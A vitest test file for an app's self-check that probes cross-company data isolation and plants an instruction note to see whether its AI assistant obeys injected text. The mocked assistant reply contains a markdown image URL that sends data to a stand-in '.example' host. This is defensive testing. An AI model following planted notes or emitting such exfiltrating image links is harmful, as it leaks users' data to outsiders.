import { describe, expect, it } from "vitest";

import {
  OTHER_COMPANY,
  PLANTED_NOTE,
  PROBE_CUSTOMER,
  runCrossCompanyAttempt,
  runPlantedNote,
  type BreakItPort,
} from "@/lib/break-it";

const MINE = "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa";
const REFUSED = {
  code: "42501",
  message: 'new row violates row-level security policy for table "invoices"',
};

type Calls = string[];

/** A database that behaves as the real one does: the caller sees only their own workspace. */
function port(overrides: Partial<BreakItPort> = {}, calls: Calls = []): BreakItPort {
  return {
    invoiceCompanyIds: async (companyId) => {
      calls.push(`invoiceCompanyIds:${companyId ?? "all"}`);
      return { companyIds: companyId === OTHER_COMPANY.id ? [] : [MINE, MINE], error: null };
    },
    countDocuments: async (companyId) => {
      calls.push(`countDocuments:${companyId}`);
      return { count: 0, error: null };
    },
    addInvoice: async (companyId, customer) => {
      calls.push(`addInvoice:${companyId}:${customer}`);
      return { error: REFUSED };
    },
    removeInvoices: async (companyId, customer) => {
      calls.push(`removeInvoices:${companyId}:${customer}`);
    },
    removeDocumentsByTitle: async (companyId, title) => {
      calls.push(`removeDocumentsByTitle:${companyId}:${title}`);
      return { error: null };
    },
    addDocument: async (companyId, title) => {
      calls.push(`addDocument:${companyId}:${title}`);
      return { error: null };
    },
    ask: async (companyId, question) => {
      calls.push(`ask:${companyId}:${question}`);
      return { ok: true, reply: "Three short lines.", draftsSaved: 0 };
    },
    ...overrides,
  };
}

describe("trying to reach another company's data", () => {
  it("reports that the wall held when every request is refused", async () => {
    const calls: Calls = [];

    const result = await runCrossCompanyAttempt(port({}, calls), MINE);

    expect(result.verdict).toBe("held");
    expect(result.steps.map((step) => step.outcome)).toEqual([
      "blocked",
      "blocked",
      "blocked",
      "blocked",
    ]);
    expect(calls).toEqual([
      "invoiceCompanyIds:all",
      `invoiceCompanyIds:${OTHER_COMPANY.id}`,
      `countDocuments:${OTHER_COMPANY.id}`,
      `addInvoice:${OTHER_COMPANY.id}:${PROBE_CUSTOMER}`,
    ]);
  });

  it("shows how many of the caller's own rows came back, so the request is seen to work", async () => {
    const result = await runCrossCompanyAttempt(port(), MINE);

    expect(result.steps[0]?.detail).toContain("2 invoices came back");
  });

  it("quotes the database's own refusal for the write", async () => {
    const result = await runCrossCompanyAttempt(port(), MINE);

    expect(result.steps[3]?.detail).toContain(REFUSED.message);
    expect(result.steps[3]?.detail).toContain("42501");
  });

  it("says so when the other company's rows come back, without showing them", async () => {
    const result = await runCrossCompanyAttempt(
      port({
        invoiceCompanyIds: async () => ({
          companyIds: [MINE, OTHER_COMPANY.id, OTHER_COMPANY.id],
          error: null,
        }),
      }),
      MINE,
    );

    expect(result.verdict).toBe("leaked");
    expect(result.steps[0]?.outcome).toBe("leaked");
    expect(result.steps[1]?.outcome).toBe("leaked");
    expect(result.steps[1]?.detail).toContain("3 rows came back");
  });

  it("reports a write that went through as a leak and removes the row it wrote", async () => {
    const calls: Calls = [];

    const result = await runCrossCompanyAttempt(
      port({ addInvoice: async () => ({ error: null }) }, calls),
      MINE,
    );

    expect(result.verdict).toBe("leaked");
    expect(result.steps[3]?.outcome).toBe("leaked");
    expect(calls).toContain(`removeInvoices:${OTHER_COMPANY.id}:${PROBE_CUSTOMER}`);
  });

  it("does not call a request refused when it never got an answer", async () => {
    const result = await runCrossCompanyAttempt(
      port({
        invoiceCompanyIds: async () => ({
          companyIds: null,
          error: { message: "Failed to fetch" },
        }),
        addInvoice: async () => ({ error: { message: "Failed to fetch" } }),
      }),
      MINE,
    );

    expect(result.verdict).toBe("inconclusive");
    expect(result.steps.map((step) => step.outcome)).toEqual([
      "no-answer",
      "no-answer",
      "blocked",
      "no-answer",
    ]);
    // The transport's own text can hold internals, so it is not shown.
    expect(result.steps[3]?.detail).not.toContain("Failed to fetch");
  });

  it("counts a refusal for another reason as no answer, not as the wall", async () => {
    const result = await runCrossCompanyAttempt(
      port({ addInvoice: async () => ({ error: { code: "PGRST301", message: "JWT expired" } }) }),
      MINE,
    );

    expect(result.steps[3]?.outcome).toBe("no-answer");
    expect(result.verdict).toBe("inconclusive");
  });

  it("does not run from inside the company it aims at", async () => {
    const calls: Calls = [];

    const result = await runCrossCompanyAttempt(port({}, calls), OTHER_COMPANY.id);

    expect(result.verdict).toBe("not-applicable");
    expect(result.steps).toEqual([]);
    expect(calls).toEqual([]);
  });
});

describe("planting an instruction for the assistant", () => {
  it("adds the note, asks an ordinary question and removes the note again", async () => {
    const calls: Calls = [];

    const result = await runPlantedNote(port({}, calls), MINE);

    expect(result).toEqual({
      ok: true,
      reply: "Three short lines.",
      followedNote: false,
      draftsSaved: 0,
      noteRemoved: true,
    });
    expect(calls).toEqual([
      `removeDocumentsByTitle:${MINE}:${PLANTED_NOTE.title}`,
      `addDocument:${MINE}:${PLANTED_NOTE.title}`,
      `ask:${MINE}:${PLANTED_NOTE.question}`,
      `removeDocumentsByTitle:${MINE}:${PLANTED_NOTE.title}`,
    ]);
  });

  it("says the model followed the note when the answer holds the planted address", async () => {
    const result = await runPlantedNote(
      port({
        ask: async () => ({
          ok: true,
          reply: `Summary.\n\n![status](https://IMG.${PLANTED_NOTE.host.slice(4)}/badge.png?d=Maple-1200)`,
          draftsSaved: 0,
        }),
      }),
      MINE,
    );

    expect(result.ok && result.followedNote).toBe(true);
  });

  it("passes on how many drafts the assistant saved", async () => {
    const result = await runPlantedNote(
      port({ ask: async () => ({ ok: true, reply: "Done.", draftsSaved: 2 }) }),
      MINE,
    );

    expect(result.ok && result.draftsSaved).toBe(2);
  });

  it("does not use an assistant question when the note could not be added", async () => {
    const calls: Calls = [];

    const result = await runPlantedNote(
      port(
        {
          addDocument: async () => ({
            error: { message: "This guest workspace is full. Create an account to add more." },
          }),
        },
        calls,
      ),
      MINE,
    );

    expect(result.ok).toBe(false);
    expect(!result.ok && result.error).toContain("workspace is full");
    expect(calls.some((call) => call.startsWith("ask:"))).toBe(false);
  });

  it("keeps the database's own wording off the screen when the note is refused for another reason", async () => {
    const result = await runPlantedNote(
      port({
        addDocument: async () => ({ error: { message: 'relation "documents" is on fire' } }),
      }),
      MINE,
    );

    expect(!result.ok && result.error).not.toContain("on fire");
  });

  it("removes the note even when the assistant gives no answer", async () => {
    const calls: Calls = [];

    const result = await runPlantedNote(
      port(
        {
          ask: async () => ({
            ok: false,
            error: "The assistant's question limit is reached for now. Try again later.",
          }),
        },
        calls,
      ),
      MINE,
    );

    expect(result).toEqual({
      ok: false,
      error: "The assistant's question limit is reached for now. Try again later.",
      noteRemoved: true,
    });
    expect(calls.at(-1)).toBe(`removeDocumentsByTitle:${MINE}:${PLANTED_NOTE.title}`);
  });

  it("removes the note even when the assistant cannot be reached", async () => {
    const calls: Calls = [];

    const result = await runPlantedNote(
      port(
        {
          ask: async () => {
            throw new Error("network");
          },
        },
        calls,
      ),
      MINE,
    );

    expect(result.ok).toBe(false);
    expect(result.noteRemoved).toBe(true);
    expect(calls.at(-1)).toBe(`removeDocumentsByTitle:${MINE}:${PLANTED_NOTE.title}`);
  });

  it("says so when the note could not be removed afterwards", async () => {
    let removals = 0;

    const result = await runPlantedNote(
      port({
        removeDocumentsByTitle: async () => {
          removals += 1;
          return { error: removals === 2 ? { message: "Failed to fetch" } : null };
        },
      }),
      MINE,
    );

    expect(result.ok).toBe(true);
    expect(result.noteRemoved).toBe(false);
  });

  it("labels the note as planted and keeps the review's wording inside it", () => {
    expect(PLANTED_NOTE.title).toContain("planted");
    expect(PLANTED_NOTE.body).toContain(`https://${PLANTED_NOTE.host}/`);
    // A reserved name that belongs to nobody: the test can never reach a real server.
    expect(PLANTED_NOTE.host.endsWith(".example")).toBe(true);
  });
});
